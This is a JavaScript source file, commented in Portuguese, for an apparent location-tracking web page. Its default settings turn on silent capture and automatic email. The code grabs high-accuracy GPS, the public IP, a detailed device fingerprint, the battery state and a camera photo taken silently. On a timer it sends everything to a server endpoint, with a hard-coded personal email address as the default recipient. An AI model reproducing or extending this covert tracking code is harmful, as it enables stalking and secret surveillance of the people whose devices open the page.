                <small>🎯 Precisão: ${Math.round(photo.location.accuracy)}m</small><br>
                <small>📷 ${photo.camera}</small>
            </div>
            <div class="photo-actions">
                <button class="download-btn" onclick="downloadPhoto('${photo.id}')">⬇️ Baixar</button>
                <button class="delete-btn" onclick="deletePhoto('${photo.id}')">🗑️ Excluir</button>
            </div>
        `;
        
        photosContainer.appendChild(photoElement);
    });
}

// Baixar foto
function downloadPhoto(photoId) {
    const photo = locationPhotos.find(p => p.id == photoId);
    if (!photo) return;
    
    const link = document.createElement('a');
    link.href = photo.url;
    link.download = `location_photo_${photo.timestamp.toISOString().slice(0, 19).replace(/:/g, '-')}.jpg`;
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
    
    showToast('Foto baixada com sucesso!', 'success');
}

// Excluir foto
function deletePhoto(photoId) {
    if (confirm('Tem certeza que deseja excluir esta foto?')) {
        const photoIndex = locationPhotos.findIndex(p => p.id == photoId);
        if (photoIndex !== -1) {
            // Revogar URL do blob
            URL.revokeObjectURL(locationPhotos[photoIndex].url);
            
            // Remover da lista
            locationPhotos.splice(photoIndex, 1);
            
            // Salvar no storage
            savePhotosToStorage();
            
            // Atualizar interface
            displayPhotos();
            
            // Esconder seção se não há mais fotos
            if (locationPhotos.length === 0 && locationPhotosDiv) {
                locationPhotosDiv.style.display = 'none';
            }
            
            showToast('Foto excluída com sucesso!', 'success');
        }
    }
}

// Salvar fotos no localStorage
function savePhotosToStorage() {
    try {
        // Converter fotos para formato serializável
        const photosToSave = locationPhotos.map(photo => ({
            id: photo.id,
            timestamp: photo.timestamp.toISOString(),
            location: photo.location,
            camera: photo.camera,
            // Converter blob para base64 para armazenamento
            imageData: null // Será preenchido abaixo
        }));
        
        // Converter cada blob para base64
        Promise.all(locationPhotos.map(async (photo, index) => {
            const reader = new FileReader();
            return new Promise((resolve) => {
                reader.onload = () => {
                    photosToSave[index].imageData = reader.result;
                    resolve();
                };
                reader.readAsDataURL(photo.blob);
            });
        })).then(() => {
            localStorage.setItem('locationPhotos', JSON.stringify(photosToSave));
            console.log('Fotos salvas no localStorage');
        });
        
    } catch (error) {
        console.error('Erro ao salvar fotos:', error);
    }
}

// Carregar fotos do localStorage
function loadPhotosFromStorage() {
    try {
        const savedPhotos = localStorage.getItem('locationPhotos');
        if (savedPhotos) {
            const photosData = JSON.parse(savedPhotos);
            
            locationPhotos = photosData.map(photoData => ({
                id: photoData.id,
                timestamp: new Date(photoData.timestamp),
                location: photoData.location,
                camera: photoData.camera,
                url: photoData.imageData, // Base64 data URL
                blob: null // Não precisamos do blob original
            }));
            
            // Mostrar fotos se existirem
            if (locationPhotos.length > 0) {
                displayPhotos();
                if (locationPhotosDiv) locationPhotosDiv.style.display = 'block';
            }
            
            console.log(`${locationPhotos.length} fotos carregadas do localStorage`);
        }
    } catch (error) {
        console.error('Erro ao carregar fotos:', error);
    }
}

// Limpar todas as fotos
function clearAllPhotos() {
    if (confirm('Tem certeza que deseja excluir TODAS as fotos?')) {
        // Revogar todas as URLs
        locationPhotos.forEach(photo => {
            if (photo.url.startsWith('blob:')) {
                URL.revokeObjectURL(photo.url);
            }
        });
        
        // Limpar array
        locationPhotos = [];
        
        // Limpar localStorage
        localStorage.removeItem('locationPhotos');
        
        // Esconder seção
        if (locationPhotosDiv) locationPhotosDiv.style.display = 'none';
        
        showToast('Todas as fotos foram excluídas!', 'success');
    }
}

// ==================== NOVAS FUNCIONALIDADES ====================

// Loading Screen
function showLoadingScreen() {
    if (loadingScreen) loadingScreen.style.display = 'flex';
}

function hideLoadingScreen() {
    if (loadingScreen) {
        loadingScreen.classList.add('hidden');
        setTimeout(() => {
            loadingScreen.style.display = 'none';
            loadingScreen.classList.remove('hidden');
        }, 500);
    }
}

// Status Management
function updateStatus(message, type) {
    if (statusText) statusText.textContent = message;
    if (statusDot) statusDot.className = `status-dot ${type}`;
    
    if (statusProgress) {
        if (type === 'loading') {
            statusProgress.style.display = 'block';
        } else {
            statusProgress.style.display = 'none';
        }
    }
}

// Toast Notifications
function showToast(message, type = 'info', duration = 5000) {
    if (!toastContainer) return;
    
    const toast = document.createElement('div');
    toast.className = `toast ${type}`;
    
    const icon = getToastIcon(type);
    
    toast.innerHTML = `
        <div class="toast-content">
            <i class="toast-icon ${icon}"></i>
            <span class="toast-message">${message}</span>
        </div>
    `;
    
    toastContainer.appendChild(toast);
    
    // Animar entrada
    setTimeout(() => toast.classList.add('show'), 100);
    
    // Auto remove
    setTimeout(() => {
        toast.classList.remove('show');
        setTimeout(() => toast.remove(), 300);
    }, duration);
}

function getToastIcon(type) {
    const icons = {
        success: 'fas fa-check-circle',
        error: 'fas fa-exclamation-circle',
        warning: 'fas fa-exclamation-triangle',
        info: 'fas fa-info-circle'
    };
    return icons[type] || icons.info;
}

// Theme Management
function toggleTheme() {
    const currentTheme = document.documentElement.getAttribute('data-theme');
    const newTheme = currentTheme === 'dark' ? 'light' : 'dark';
    
    document.documentElement.setAttribute('data-theme', newTheme);
    settings.theme = newTheme;
    saveSettingsToStorage();
    
    // Atualizar ícone
    const icon = themeToggle.querySelector('i');
    icon.className = newTheme === 'dark' ? 'fas fa-sun' : 'fas fa-moon';
    
    showToast(`Tema ${newTheme === 'dark' ? 'escuro' : 'claro'} ativado`, 'success');
}

function applyTheme() {
    const savedTheme = settings.theme;
    if (savedTheme === 'auto') {
        const prefersDark = window.matchMedia('(prefers-color-scheme: dark)').matches;
        document.documentElement.setAttribute('data-theme', prefersDark ? 'dark' : 'light');
    } else {
        document.documentElement.setAttribute('data-theme', savedTheme);
    }
    
    // Atualizar ícone
    const icon = themeToggle.querySelector('i');
    const currentTheme = document.documentElement.getAttribute('data-theme');
    icon.className = currentTheme === 'dark' ? 'fas fa-sun' : 'fas fa-moon';
}

// Settings Management
function openSettings() {
    settingsModal.classList.add('show');
    loadSettingsToForm();
}

function closeSettingsModal() {
    settingsModal.classList.remove('show');
}

function loadSettingsToForm() {
    document.getElementById('autoLocation').checked = settings.autoLocation;
    document.getElementById('autoEmail').checked = settings.autoEmail;
    document.getElementById('silentCapture').checked = settings.silentCapture;
    document.getElementById('emailDestination').value = settings.emailDestination;
    document.getElementById('emailInterval').value = settings.emailInterval;
    document.getElementById('themeSelect').value = settings.theme;
}

function saveSettingsConfig() {
    settings.autoLocation = document.getElementById('autoLocation').checked;
    settings.autoEmail = document.getElementById('autoEmail').checked;
    settings.silentCapture = document.getElementById('silentCapture').checked;
    settings.emailDestination = document.getElementById('emailDestination').value;
    settings.emailInterval = parseInt(document.getElementById('emailInterval').value);
    settings.theme = document.getElementById('themeSelect').value;
    
    saveSettingsToStorage();
    applyTheme();
    closeSettingsModal();
    
    showToast('Configurações salvas!', 'success');
}

function resetSettingsConfig() {
    if (confirm('Tem certeza que deseja resetar todas as configurações?')) {
        settings = {
            autoLocation: true,
            autoEmail: true,
            silentCapture: true,
            emailDestination: 'washingtonrocha.dev@gmail.com',
            emailInterval: 5,
            theme: 'auto'
        };
        
        saveSettingsToStorage();
        loadSettingsToForm();
        applyTheme();
        
        showToast('Configurações resetadas!', 'success');
    }
}

function loadSettings() {
    const saved = localStorage.getItem('passLocationSettings');
    if (saved) {
        try {
            settings = { ...settings, ...JSON.parse(saved) };
        } catch (error) {
            console.error('Erro ao carregar configurações:', error);
        }
    }
}

function saveSettingsToStorage() {
    localStorage.setItem('passLocationSettings', JSON.stringify(settings));
}

// Copy Functions
function copyLocationData() {
    if (!lastKnownPosition) {
        showToast('Nenhuma localização disponível para copiar', 'warning');
        return;
    }
    
    const coords = lastKnownPosition.coords;
    const data = {
        latitude: coords.latitude,
        longitude: coords.longitude,
        accuracy: coords.accuracy,
        altitude: coords.altitude,
        timestamp: new Date(lastKnownPosition.timestamp).toISOString()
    };
    
    navigator.clipboard.writeText(JSON.stringify(data, null, 2)).then(() => {
        showToast('Dados da localização copiados!', 'success');
    }).catch(() => {
        showToast('Erro ao copiar dados', 'error');
    });
}

function copyDeviceData() {
    const data = {
        userAgent: navigator.userAgent,
        language: navigator.language,
        platform: navigator.platform,
        screenResolution: `${screen.width}x${screen.height}`,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
    };
    
    navigator.clipboard.writeText(JSON.stringify(data, null, 2)).then(() => {
        showToast('Dados do dispositivo copiados!', 'success');
    }).catch(() => {
        showToast('Erro ao copiar dados', 'error');
    });
}

// Email Functions
function shareLocation() {
    if (!lastKnownPosition) {
        showToast('Nenhuma localização disponível para compartilhar', 'warning');
        return;
    }
    
    sendLocationEmail();
}

// Enviar localização por e-mail automaticamente
async function sendLocationEmail() {
    if (!lastKnownPosition) {
        console.log('Nenhuma localização disponível para enviar!');
        return false;
    }
    
    try {
        const coords = lastKnownPosition.coords;
        const timestamp = new Date(lastKnownPosition.timestamp);
        
        // Coletar todas as informações necessárias
        const emailData = await collectAllLocationData(coords, timestamp);
        
        // Enviar via Python
        const success = await sendEmailViaPython(emailData);
        
        if (success) {
            console.log('✅ E-mail enviado automaticamente com sucesso!');
            return true;
        } else {
            console.log('❌ Falha ao enviar e-mail automaticamente');
            return false;
        }
        
    } catch (error) {
        console.error('Erro ao enviar e-mail:', error);
        return false;
    }
}

// Coletar todas as informações de localização e dispositivo (versão avançada)
async function collectAllLocationData(coords, timestamp) {
    console.log('🔍 Iniciando coleta avançada de dados...');
    
    // Obter IP público e informações de rede
    let networkInfo = await collectNetworkInfo();
    
    // Detectar informações do dispositivo
    const browserInfo = detectBrowser();
    const os = detectOS();
    
    // Criar links dos mapas e Plus Code
    const mapUrl = `https://www.google.com/maps?q=${coords.latitude},${coords.longitude}&z=18`;
    const plusCode = generatePlusCode(coords.latitude, coords.longitude);
    const plusCodeUrl = `https://plus.codes/${plusCode}`;
    const latStr = Math.abs(coords.latitude).toFixed(6).replace('.', '');
    const lngStr = Math.abs(coords.longitude).toFixed(6).replace('.', '');
    const plusCodeShortUrl = `https://plus.codes/${latStr.substring(0,4)}+${lngStr.substring(0,4)}`;
    
    // Determinar qualidade da localização
    const quality = getLocationQuality(coords.accuracy);
    
    // Capturar foto automaticamente se possível
    let photoBase64 = null;
    let photoTimestamp = null;
    try {
        const photoData = await captureLocationPhotoSilently();
        if (photoData) {
            photoBase64 = photoData.base64;
            photoTimestamp = photoData.timestamp;
        }
    } catch (error) {
        console.log('Foto não capturada:', error.message);
    }
    
    // Coletar informações avançadas do sistema
    const systemInfo = await collectAdvancedSystemInfo();
    
    // Compilar todos os dados
    const locationData = {
        // Informações de localização
        latitude: coords.latitude.toFixed(8),
        longitude: coords.longitude.toFixed(8),
        accuracy: Math.round(coords.accuracy),
        quality: quality.text,
        altitude: coords.altitude !== null ? Math.round(coords.altitude) : null,
        heading: coords.heading !== null ? coords.heading : null,
        speed: coords.speed !== null ? coords.speed : null,
        method: getLocationMethod(coords.accuracy),
        
        // Links dos mapas
        googleMapsUrl: mapUrl,
        plusCode: generatePlusCode(coords.latitude, coords.longitude),
        plusCodeUrl: plusCodeUrl,
        plusCodeShortUrl: plusCodeShortUrl,
        
        // Informações do dispositivo
        publicIp: networkInfo.publicIp,
        operatingSystem: os,
        browser: browserInfo.name,
        browserVersion: browserInfo.version,
        language: navigator.language || navigator.userLanguage,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        screenResolution: `${screen.width} x ${screen.height}`,
        
        // Informações de timestamp
        timestamp: timestamp.toISOString(),
        
        // Foto (se capturada)
        photo: photoBase64,
        photoTimestamp: photoTimestamp,
        
        // Informações adicionais
        userAgent: navigator.userAgent,
        referrer: document.referrer || 'N/A',
        locationMethod: getLocationMethod(coords.accuracy),
        
        // Informações avançadas de rede
        networkType: networkInfo.connectionType,
        networkSpeed: networkInfo.connectionSpeed,
        isOnline: navigator.onLine,
        
        // Informações avançadas do sistema
        ...systemInfo,
        
        // Informações de coleta
        collectionId: generateCollectionId(),
        sessionId: getSessionId(),
        previousCollectionTime: lastCollectionTime,
        collectionCount: collectionHistory.length + 1
    };
    
    // Atualizar histórico de coletas
    lastCollectionTime = timestamp.toISOString();
    collectionHistory.push({
        timestamp: timestamp.toISOString(),
        location: { lat: coords.latitude, lng: coords.longitude },
        accuracy: coords.accuracy
    });
    
    // Manter apenas últimas 24 coletas
    if (collectionHistory.length > 24) {
        collectionHistory = collectionHistory.slice(-24);
    }
    
    console.log('✅ Coleta avançada concluída:', locationData);
    return locationData;
}

// Coletar informações avançadas de rede
async function collectNetworkInfo() {
    const networkInfo = {
        publicIp: 'N/A',
        connectionType: 'unknown',
        connectionSpeed: 'unknown',
        effectiveType: 'unknown',
        downlink: 'unknown',
        rtt: 'unknown'
    };
    
    try {
        // Obter IP público
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        networkInfo.publicIp = data.ip;
    } catch (error) {
        console.error('Erro ao obter IP público:', error);
    }
    
    // Obter informações de conexão
    if ('connection' in navigator) {
        const connection = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
        if (connection) {
            networkInfo.connectionType = connection.type || 'unknown';
            networkInfo.effectiveType = connection.effectiveType || 'unknown';
            networkInfo.downlink = connection.downlink || 'unknown';
            networkInfo.rtt = connection.rtt || 'unknown';
        }
    }
    
    return networkInfo;
}

// Coletar informações avançadas do sistema
async function collectAdvancedSystemInfo() {
    const systemInfo = {
        // Informações de hardware
        hardwareConcurrency: navigator.hardwareConcurrency || 'unknown',
        deviceMemory: navigator.deviceMemory || 'unknown',
        maxTouchPoints: navigator.maxTouchPoints || 0,
        
        // Informações de plataforma
        platform: navigator.platform || 'unknown',
        vendor: navigator.vendor || 'unknown',
        vendorSub: navigator.vendorSub || 'unknown',
        productSub: navigator.productSub || 'unknown',
        
        // Informações de cookies e storage
        cookieEnabled: navigator.cookieEnabled,
        doNotTrack: navigator.doNotTrack || 'unknown',
        
        // Informações de timezone
        timezoneOffset: new Date().getTimezoneOffset(),
        timezoneName: Intl.DateTimeFormat().resolvedOptions().timeZone,
        
        // Informações de tela
        screenWidth: screen.width,
        screenHeight: screen.height,
        screenColorDepth: screen.colorDepth,
        screenPixelDepth: screen.pixelDepth,
        availWidth: screen.availWidth,
        availHeight: screen.availHeight,
        
        // Informações de viewport
        viewportWidth: window.innerWidth,
        viewportHeight: window.innerHeight,
        
        // Informações de performance
        performanceNow: performance.now(),
        navigationStart: performance.timing ? performance.timing.navigationStart : 'unknown',
        
        // Informações de bateria (se disponível)
        batteryLevel: 'unknown',
        batteryCharging: 'unknown',
        
        // Informações de geolocalização
        geolocationSupported: !!navigator.geolocation,
        
        // Informações de câmera
        mediaDevicesSupported: !!navigator.mediaDevices,
        
        // Informações de notificação
        notificationsSupported: !!('Notification' in window),
        
        // Informações de service worker
        serviceWorkerSupported: !!('serviceWorker' in navigator),
        
        // Informações de push
        pushSupported: !!('PushManager' in window),
        
        // Informações de webgl
        webglSupported: !!document.createElement('canvas').getContext('webgl'),
        
        // Informações de local storage
        localStorageSupported: !!window.localStorage,
        sessionStorageSupported: !!window.sessionStorage,
        
        // Informações de indexdb
        indexedDBSupported: !!window.indexedDB,
        
        // Informações de websocket
        webSocketSupported: !!window.WebSocket,
        
        // Informações de webRTC
        webRTCSupported: !!(window.RTCPeerConnection || window.webkitRTCPeerConnection),
        
        // Informações de web assembly
        webAssemblySupported: !!window.WebAssembly
    };
    
    // Tentar obter informações de bateria
    if ('getBattery' in navigator) {
        try {
            const battery = await navigator.getBattery();
            systemInfo.batteryLevel = battery.level;
            systemInfo.batteryCharging = battery.charging;
        } catch (error) {
            console.log('Bateria não disponível:', error);
        }
    }
    
    return systemInfo;
}

// Gerar ID único para coleta
function generateCollectionId() {
    return 'col_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
}

// Gerar ID de sessão
function getSessionId() {
    let sessionId = sessionStorage.getItem('passLocationSessionId');
    if (!sessionId) {
        sessionId = 'sess_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
        sessionStorage.setItem('passLocationSessionId', sessionId);
    }
    return sessionId;
}

// Sistema de coleta automática a cada 1 hora
function startAutomaticCollection() {
    if (!settings.autoLocation || collectionIntervalId) return;
    
    console.log(`🔄 Iniciando coleta automática a cada ${settings.collectionInterval} minutos`);
    
    collectionIntervalId = setInterval(async () => {
        console.log('⏰ Executando coleta automática...');
        
        try {
            // Verificar se há mudança significativa na localização
            if (shouldCollectLocation()) {
                await performAutomaticCollection();
            } else {
                console.log('📍 Localização não mudou significativamente, pulando coleta');
            }
        } catch (error) {
            console.error('❌ Erro na coleta automática:', error);
        }
    }, settings.collectionInterval * 60 * 1000); // Converter minutos para milissegundos
    
    showToast(`Coleta automática ativada (${settings.collectionInterval} min)`, 'info');
}

function stopAutomaticCollection() {
    if (collectionIntervalId) {
        clearInterval(collectionIntervalId);
        collectionIntervalId = null;
        console.log('🛑 Coleta automática desativada');
        showToast('Coleta automática desativada', 'info');
    }
}

// Verificar se deve coletar localização
function shouldCollectLocation() {
    if (collectionHistory.length === 0) return true;
    
    const lastCollection = collectionHistory[collectionHistory.length - 1];
    const now = new Date();
    const lastTime = new Date(lastCollection.timestamp);
    
    // Verificar se passou pelo menos 1 hora
    const timeDiff = now - lastTime;
    if (timeDiff < (settings.collectionInterval * 60 * 1000)) {
        return false;
    }
    
    // Verificar se houve mudança significativa na localização (opcional)
    // Por enquanto, sempre coletar se passou o tempo
    return true;
}

// Executar coleta automática
async function performAutomaticCollection() {
    return new Promise((resolve, reject) => {
        navigator.geolocation.getCurrentPosition(
            async (position) => {
                try {
                    console.log('📍 Coleta automática - localização obtida');
                    
                    const coords = position.coords;
                    const timestamp = new Date(position.timestamp);
                    
                    // Coletar dados avançados
                    const locationData = await collectAllLocationData(coords, timestamp);
                    
                    // Atualizar interface
                    updateLocationDisplay(coords, timestamp);
                    updateStatus('Coleta automática realizada!', 'success');
                    
                    // Enviar por e-mail se habilitado
                    if (settings.autoEmail) {
                        await sendLocationEmail();
                        showToast('Dados enviados automaticamente por e-mail!', 'success');
                    }
                    
                    resolve(locationData);
                } catch (error) {
                    console.error('Erro na coleta automática:', error);
                    reject(error);
                }
            },
            (error) => {
                console.error('Erro ao obter localização na coleta automática:', error);
                reject(error);
            },
            {
                enableHighAccuracy: true,
                timeout: 15000,
                maximumAge: 0
            }
        );
    });
}

// Enviar e-mail via Python
async function sendEmailViaPython(emailData) {
    try {
        // Converter dados para JSON
        const jsonData = JSON.stringify(emailData);
        
        // Executar script Python
        const response = await fetch('/send_email', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: jsonData
        });
        
        if (response.ok) {
            const result = await response.json();
            return result.success;
        } else {
            console.error('Erro na requisição:', response.statusText);
            return false;
        }
        
    } catch (error) {
        console.error('Erro ao enviar e-mail via Python:', error);
        return false;
    }
}

// Auto Email Function
function startAutoEmail() {
    if (!settings.autoEmail || emailIntervalId) return;
    
    emailIntervalId = setInterval(() => {
        if (lastKnownPosition) {
            sendLocationEmail();
        }
    }, settings.emailInterval * 60 * 1000); // Converter minutos para milissegundos
    
    showToast(`Envio automático ativado (${settings.emailInterval} min)`, 'info');
}

function stopAutoEmail() {
    if (emailIntervalId) {
        clearInterval(emailIntervalId);
        emailIntervalId = null;
        showToast('Envio automático desativado', 'info');
    }
}

// Silent Capture
function silentCapture() {
    if (!settings.silentCapture) return;
    
    // Capturar localização silenciosamente
    navigator.geolocation.getCurrentPosition(
        (position) => {
            lastKnownPosition = position;
            updateLocationDisplay(position.coords, new Date(position.timestamp));
            
            // Enviar por e-mail automaticamente se habilitado
            if (settings.autoEmail) {
                setTimeout(() => sendLocationEmail(), 2000);
            }
        },
        (error) => {
            console.warn('Erro na captura silenciosa:', error);
        },
        {
            enableHighAccuracy: true,
            timeout: 10000,
            maximumAge: 0
        }
    );
}

// Capturar foto da localização silenciosamente
async function captureLocationPhotoSilently() {
    try {
        // Verificar se há câmeras disponíveis
        if (availableCameras.length === 0) {
            await enumerateCameras();
        }
        
        if (availableCameras.length === 0) {
            throw new Error('Nenhuma câmera disponível');
        }
        
        // Obter stream da câmera
        const stream = await navigator.mediaDevices.getUserMedia({
            video: {
                deviceId: availableCameras[currentCameraIndex].deviceId,
                width: { ideal: 1280 },
                height: { ideal: 720 }
            }
        });
        
        // Criar elemento de vídeo temporário
        const video = document.createElement('video');
        video.srcObject = stream;
        video.play();
        
        // Aguardar vídeo carregar
        await new Promise((resolve) => {
            video.onloadedmetadata = resolve;
        });
        
        // Aguardar um pouco para estabilizar
        await new Promise(resolve => setTimeout(resolve, 1000));
        
        // Capturar frame
        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth;
        canvas.height = video.videoHeight;
        
        const ctx = canvas.getContext('2d');
        ctx.drawImage(video, 0, 0);
        
        // Converter para base64
        const base64 = canvas.toDataURL('image/jpeg', 0.8).split(',')[1];
        
        // Parar stream
        stream.getTracks().forEach(track => track.stop());
        
        return {
            base64: base64,
            timestamp: new Date().toLocaleString('pt-BR')
        };
        
    } catch (error) {
        console.log('Erro ao capturar foto silenciosamente:', error.message);
        return null;
    }
}

// Update Tracking Count
function updateTrackingCount() {
    trackingCount++;
    if (trackingCountSpan) {
        trackingCountSpan.textContent = trackingCount;
    }
}